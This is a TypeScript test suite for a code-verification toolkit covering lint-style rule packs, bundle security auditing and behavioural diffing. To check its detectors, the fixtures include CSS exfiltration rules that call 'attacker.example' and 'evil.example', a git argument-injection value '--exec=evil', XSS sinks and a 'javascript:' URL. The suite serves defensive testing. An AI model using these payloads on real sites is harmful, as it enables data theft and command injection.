import { describe, expect, test } from "bun:test"
import { readdirSync, readFileSync } from "node:fs"
import { join } from "node:path"
import { defineConfig, presets, resolveConfigRules, runRules, type ProjectSnapshot } from "../src/index"
import {
  ALL_BUILTIN_PLUGINS,
  a11yStrictPlugin,
  agenticPlugin,
  compliancePlugin,
  corePlugin,
  cssPlugin,
  cssMarkupPlugin,
  listAllRules,
  performancePlugin,
  reactPlugin,
  securityStrictPlugin,
} from "../src/plugins/index"
import { auditBuiltBundle } from "../src/verify/bundle"
import { diffBehavioralSnapshots, diffGitBehavior } from "../src/verify/diff"
import { checkDifferentialExecution } from "../src/verify/differential"
import { isTearAvailable, loadTearAdapter, runTearDstScenario } from "../src/verify/tear"

const makeProject = (files: Readonly<Record<string, string>>, flags: Partial<ProjectSnapshot> = {}): ProjectSnapshot => ({
  rootDir: ".",
  files: Object.keys(files),
  readFile: (rel) => files[rel],
  ...flags,
})

describe("first-party declarative plugin packs", () => {
  test("exports all 9 packs with unique rule IDs and expected presets", () => {
    expect(ALL_BUILTIN_PLUGINS).toEqual([
      corePlugin,
      reactPlugin,
      a11yStrictPlugin,
      securityStrictPlugin,
      compliancePlugin,
      agenticPlugin,
      performancePlugin,
      cssPlugin,
      cssMarkupPlugin,
    ])
    const rules = listAllRules()
    expect(rules.length).toBeGreaterThanOrEqual(45)
    const ids = rules.map((r) => r.id)
    expect(new Set(ids).size).toBe(ids.length)

    for (const r of corePlugin.rules) {
      expect(r.category).toBe("correctness")
      expect(r.preset).toBe("recommended")
    }
    for (const r of reactPlugin.rules) {
      expect(r.category).toBe("correctness")
      expect(r.preset).toBe("recommended")
    }
    for (const r of a11yStrictPlugin.rules) {
      expect(r.category).toBe("policy")
      expect(r.preset).toBe("a11yStrict")
    }
    for (const r of securityStrictPlugin.rules) {
      expect(r.category).toBe("policy")
      expect(r.preset).toBe("securityStrict")
    }
    for (const r of compliancePlugin.rules) {
      expect(r.category).toBe("policy")
      expect(r.preset).toBe("compliance")
    }
    for (const r of agenticPlugin.rules) {
      expect(r.category).toBe("policy")
      expect(r.preset).toBe("agentic")
    }
    for (const r of performancePlugin.rules) {
      expect(r.category).toBe("policy")
      expect(r.preset).toBe("performance")
    }
  })

  test("src/plugins/* stays 100% browser-safe portable (no node:* or Bun.*)", () => {
    const dir = join(import.meta.dir, "../src/plugins")
    const files = readdirSync(dir).filter((f) => f.endsWith(".ts"))
    expect(files.length).toBeGreaterThanOrEqual(8)
    for (const f of files) {
      const content = readFileSync(join(dir, f), "utf8")
      expect(content).not.toMatch(/from\s+["']node:/)
      expect(content).not.toMatch(/\bBun\./)
    }
  })

  test("presets.recommended enables only correctness rules and skips policy rules", () => {
    const plans = resolveConfigRules(defineConfig({ extends: [presets.recommended] }), ALL_BUILTIN_PLUGINS)
    const enabled = plans.filter((p) => p.severity !== "off")
    const disabled = plans.filter((p) => p.severity === "off")
    expect(enabled.length).toBe(corePlugin.rules.length + reactPlugin.rules.length)
    expect(enabled.every((p) => p.rule.category === "correctness")).toBe(true)
    expect(disabled.every((p) => p.rule.category === "policy")).toBe(true)
  })

  test("runRules runs recommended core & react rules and skips policy findings", async () => {
    const project = makeProject({
      "app.tsx": `
        import { useState } from "react"
        export const Counter = () => {
          const [count, setCount] = useState(0)
          return <button onClick={() => { setCount(count + 1); setCount(count + 1) }}>{count}</button>
        }
      `,
      "styles.css": `.box { min-width: 800px; background: url("https://evil.example/exfil.png"); }`,
      "flow.statechart.json": JSON.stringify({
        id: "flow",
        initial: "idle",
        nodes: [
          { id: "idle", kind: "atomic" },
          { id: "done", kind: "atomic", isTerminal: true },
        ],
        transitions: [{ id: "t1", from: "idle", to: "done", event: "GO", kind: "normal" }],
      }),
      "layout.json": JSON.stringify({
        boxes: [
          { id: "a", x: 0, y: 0, width: 100, height: 40 },
          { id: "b", x: 120, y: 0, width: 100, height: 40 },
        ],
      }),
    })

    const receipt = await runRules({
      target: "demo-app",
      project,
      config: defineConfig({ extends: [presets.recommended] }),
      builtInPlugins: ALL_BUILTIN_PLUGINS,
      providers: {
        smtCheck: async () => ({ status: "unsat" }),
      },
    })

    expect(receipt.passed).toBe(false)
    expect(receipt.findings.some((f) => f.code === "react/lost-updates")).toBe(true)
    expect(receipt.findings.some((f) => f.code.startsWith("a11y/"))).toBe(false)
    expect(receipt.findings.some((f) => f.code.startsWith("security/"))).toBe(false)
    expect(receipt.proved.some((p) => p.subject === "core/statechart")).toBe(true)
    expect(receipt.proved.some((p) => p.subject === "core/layout-overlap")).toBe(true)
  })

  test("enabling policy presets activates a11y, security, compliance, agentic, and performance rules", async () => {
    const project = makeProject(
      {
        "contrast.json": JSON.stringify({
          pairs: [{ id: "low", foreground: "#777777", background: "#888888" }],
        }),
        "styles.css": `.secret[data-token^="a"] { background: url("https://attacker.example/a"); }`,
        "compliance.json": JSON.stringify({
          pricing: {
            name: "checkout",
            displayedTotalCents: 1000,
            chargeTotalCents: 1499,
          },
        }),
        "agent-trace.json": JSON.stringify({
          initialPrivilege: "read-only",
          artifacts: [{ id: "a1", label: { integrity: "untrusted", confidentiality: "public" }, source: "web" }],
          flows: [],
          events: [
            {
              kind: "action-exec",
              step: 1,
              actionId: "delete-db",
              canonicalArgsDigest: "d1",
              singleUseNonce: "n1",
              privileged: true,
            },
          ],
        }),
        "stream-frames.json": JSON.stringify({
          frames: [
            { text: "hello world", keys: ["a", "b"] },
            { text: "hello", keys: ["a"] },
          ],
        }),
      },
      { capabilities: { aiBoundary: true } }
    )

    const receipt = await runRules({
      target: "policy-app",
      project,
      config: defineConfig({
        extends: [presets.a11yStrict, presets.securityStrict, presets.compliance, presets.agentic, presets.performance],
      }),
      builtInPlugins: ALL_BUILTIN_PLUGINS,
    })

    expect(receipt.passed).toBe(false)
    expect(receipt.findings.some((f) => f.code === "a11y/contrast")).toBe(true)
    expect(receipt.findings.some((f) => f.code === "security/css-exfil")).toBe(true)
    expect(receipt.findings.some((f) => f.code === "compliance/zero-drip-pricing")).toBe(true)
    expect(receipt.findings.some((f) => f.code === "agentic/hitl-toctou")).toBe(true)
    expect(receipt.findings.some((f) => f.code === "performance/streaming-monotonicity")).toBe(true)
  })
})

describe("verify tear, diff, bundle, and differential modules", () => {
  test("tear adapter loads gracefully and executes seeded scenario", async () => {
    const adapter = await loadTearAdapter()
    const available = await isTearAvailable()
    expect(adapter.available).toBe(available)
    const run = await runTearDstScenario(42, ({ seed }) => seed * 2n)
    expect(run.ok).toBe(true)
    expect(run.value).toBe(84n)
    expect(run.seed).toBe(42n)
  })

  test("diffBehavioralSnapshots compares statecharts, routes, and exports", async () => {
    const baseChart = {
      id: "auth",
      initial: "signedOut",
      nodes: [
        { id: "signedOut", kind: "atomic" as const },
        { id: "signedIn", kind: "atomic" as const },
      ],
      transitions: [{ id: "login", from: "signedOut", to: "signedIn", event: "LOGIN", kind: "normal" as const }],
    }
    const nextChart = {
      ...baseChart,
      nodes: [...baseChart.nodes, { id: "mfa", kind: "atomic" as const }],
    }

    const report = diffBehavioralSnapshots(
      {
        statecharts: { "auth.statechart.json": baseChart },
        routes: [{ id: "admin", pattern: "/admin", authRequired: true }],
        exports: ["foo", "bar"],
      },
      {
        statecharts: { "auth.statechart.json": nextChart },
        routes: [
          { id: "admin", pattern: "/admin", authRequired: false },
          { id: "about", pattern: "/about" },
        ],
        exports: ["foo", "baz"],
      }
    )

    expect(report.equivalent).toBe(false)
    expect(report.statecharts["auth.statechart.json"]?.addedStates).toEqual(["mfa"])
    expect(report.routes.added).toEqual(["about:/about"])
    expect(report.routes.authChanged).toEqual([{ id: "admin", before: true, after: false }])
    expect(report.exports).toEqual({ added: ["baz"], removed: ["bar"] })

    await expect(diffGitBehavior({ cwd: ".", baseRef: "--exec=evil", headRef: "HEAD" })).rejects.toThrow()
  })

  test("auditBuiltBundle reads scripts and policies from the browser tree", () => {
    const policy = "script-src 'self'; object-src 'none'; frame-ancestors 'none'; require-trusted-types-for 'script'"
    const codes = (content: string) => auditBuiltBundle([{ path: "index.html", content }]).issues.map(({ code, line }) => [code, line])
    const meta = `<meta content="${policy.replaceAll("'", "&#39;")}" http-equiv=content-security-policy>`
    expect(codes(`${meta}<!-- <script>1</script> --><script data-a=">" src="/a.js"></script><textarea><script></textarea>`)).toEqual([])
    expect(codes(`${meta}\n<script data-note=" src=x">1</script>`)).toEqual([["inline-script", 2]])
    expect(codes(`<p>text</p>${meta}`)).toEqual([["missing-csp", undefined]])
  })

  test("auditBuiltBundle catches XSS, secrets, weak CSP, use-client leaks, and Bun.* leaks", () => {
    const report = auditBuiltBundle([
      {
        path: "dist/client.js",
        content: `"use client";\nimport fs from "node:fs";\nconst key = "AKIAIOSFODNN7EXAMPLE";\nconst h = Bun.hash("x");\nel.innerHTML = "<img src=x>";\nconst u = "javascript:alert(1)";`,
        target: "browser",
      },
      {
        path: "dist/index.html",
        content: `<html><head><meta http-equiv="Content-Security-Policy" content="default-src 'self' 'unsafe-eval'"></head><body><script>1</script></body></html>`,
      },
    ])

    expect(report.ok).toBe(false)
    const codes = new Set(report.issues.map((i) => i.code))
    expect(codes.has("use-client-server-leak")).toBe(true)
    expect(codes.has("leaked-secret")).toBe(true)
    expect(codes.has("bun-global-leak")).toBe(true)
    expect(codes.has("xss-sink")).toBe(true)
    expect(codes.has("javascript-url")).toBe(true)
    expect(codes.has("weak-csp")).toBe(true)
    expect(codes.has("inline-script")).toBe(true)

    const clean = auditBuiltBundle([
      {
        path: "dist/app.js",
        content: `export const add = (a, b) => a + b;`,
        target: "browser",
      },
      {
        path: "dist/clean.html",
        content: `<html><head></head><body><script src="/app.js"></script></body></html>`,
        headers: {
          "Content-Security-Policy": "default-src 'self'; script-src 'self'; object-src 'none'; frame-ancestors 'none'; require-trusted-types-for 'script'",
        },
      },
    ])
    expect(clean.ok).toBe(true)
    expect(clean.issues.length).toBe(0)
  })

  test("checkDifferentialExecution detects value and error divergences", async () => {
    const srcFn = (a: number, b: number) => {
      if (b === 0) throw new Error("div0")
      return { sum: a + b, ratio: a / b }
    }
    const sameFn = (a: number, b: number) => {
      if (b === 0) throw new Error("div0")
      return { ratio: a / b, sum: a + b }
    }
    const buggyFn = (a: number, b: number) => ({ sum: a + b + 1, ratio: b === 0 ? NaN : a / b })

    const okReport = await checkDifferentialExecution(srcFn, sameFn, [
      [1, 2],
      [0, 0],
      [5, 0],
    ])
    expect(okReport.ok).toBe(true)
    expect(okReport.checkedCount).toBe(3)
    expect(okReport.proofLevel).toBe("property-checked")

    const failReport = await checkDifferentialExecution(srcFn, buggyFn, [
      [1, 2],
      [5, 0],
    ])
    expect(failReport.ok).toBe(false)
    expect(failReport.mismatches.length).toBe(2)
  })

  test("core view/statechart/focus rules skip unrelated JSON files without crashing", async () => {
    const project = makeProject({
      "examples/view.json": JSON.stringify({ layout: "grid" }),
      "examples/statechart.json": JSON.stringify({ version: 1 }),
      "examples/focus.json": JSON.stringify({ theme: "dark" }),
      "examples/algebra.json": "null",
    })
    const config = defineConfig({ extends: [presets.recommended] })
    const receipt = await runRules({
      target: "unrelated-json",
      project,
      config,
      builtInPlugins: [corePlugin],
    })
    expect(receipt.findings.filter((f) => f.code === "core/view-soundness")).toEqual([])
    expect(receipt.findings.filter((f) => f.code === "core/statechart")).toEqual([])
    expect(receipt.findings.filter((f) => f.code === "core/focus-trap")).toEqual([])
    expect(receipt.findings.filter((f) => f.code === "core/algebra-laws")).toEqual([])
  })
})
